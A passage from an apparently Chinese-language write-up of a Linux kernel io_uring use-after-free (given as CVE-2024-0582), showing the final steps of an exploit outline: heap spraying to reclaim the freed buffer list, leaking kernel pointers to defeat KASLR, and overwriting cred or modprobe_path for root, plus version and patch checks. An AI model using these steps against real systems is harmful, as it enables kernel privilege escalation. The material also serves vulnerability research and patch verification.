// 4. Heap spray to reclaim UAF slot (e.g., msg_msg, seq_operations, cred)
spray_kmalloc_1024(controlled_data); // reclaim io_buffer_list with fake buf_ring pointer

// 5. Complete pending requests — kernel writes to reclaimed buffer as if it were buf_ring
//    → arbitrary kernel write (controlled bid offset) or info leak via IORING_OP_READ
```

**关键原语：**
- **泄露：** 释放环后，`IORING_OP_READ` 从待处理的 `provide_buffers` 读取会泄露被重新占用的堆内容（包含 `msg_msg` 的 `m_list` 指针 → kheap/kaslr）。
- **写入：** 用 `cred` 或相邻的 `modprobe_path` 对象重新占用；完成请求会覆盖 `uid` 或函数指针。

**检测与修复检查：**
```bash
# Vulnerable kernels: 6.4 - 6.6.13, 6.7 prior to 6.7.2
uname -r
# Check patch: io_uring/io_uring.c should have io_buffer_list_put() + synchronize
grep -n "io_buffer_list_put\|pbuf.*ref" io_uring/register.c
```

**关键洞察：** 该 bug *只* 存在于**内核注册的 PBUF_RING** 路径（`register`/`unregister`），而不是通用的用户态 SQE `PROVIDE_BUFFERS` 路径。许多公开 PoC 混淆了这两者，试图释放 SQ ring 本身（那只是 `mmap` 映射的用户态内存）。成功的利用必须使用 `IORING_REGISTER_PBUF_RING` 分配内核的 `io_buffer_list`，然后让 `UNREGISTER` 与待处理的 `PROVIDE_BUFFERS` 竞争 —— UAF 就存在于这个竞争中。

**参考：** CVE-2024-0582，KernelCTF 2024，补丁 `f0b09d80f55e`（2024 年 2 月）。
